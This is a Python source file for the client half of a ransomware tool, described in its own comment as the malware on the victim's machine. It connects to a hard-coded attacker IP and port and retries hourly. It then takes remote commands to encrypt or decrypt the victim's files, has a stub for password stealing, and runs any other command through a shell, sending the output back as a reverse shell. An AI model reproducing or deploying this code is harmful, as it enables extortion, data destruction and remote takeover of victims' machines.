import socket
import subprocess
import os
from ransomware import Ransomware
import time

# Client acts as the malware on the victim's machine
ATTACKER_IP = "192.168.1.115"
ATTACKER_PORT = 5000
is_connected = False
with socket.socket() as soc:
    while not is_connected:
        try:
        # Connect to the attacker and wait for a command
            soc.connect((ATTACKER_IP, ATTACKER_PORT))  
            is_connected = True
            rans = Ransomware()
            result = "no output"
            while True:
                command = soc.recv(256).decode()
                if command.lower() == "q":
                    break 
                if command[:7] == "encrypt":
                    if command[8:] == "-f":
                        result = rans.execute_encryption(force = True)
                    else:
                        result = rans.execute_encryption()
                    
                elif command[:7] == "decrypt":
                    if command[8:] == "-f":
                        result = rans.execute_decryption(force = True)
                    else:
                        result = rans.execute_decryption()
                elif command == "steal passwords":
                    #run password_stealing
                    pass
                else:
                    if command[:2] == "cd" and len(command) > 2:
                        try:
                            os.chdir(command[3:])
                            result = os.getcwd()
                        except FileNotFoundError as e:
                            result = str(e)
                        soc.send(result.encode())
                        continue
                    # Execute the command and send back the output
                    process = subprocess.run(
                        command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE
                    )
                    result = process.stdout + process.stderr
                soc.send(result.encode() or b"No output")
        except Exception as e:
            time.sleep(3600)
        
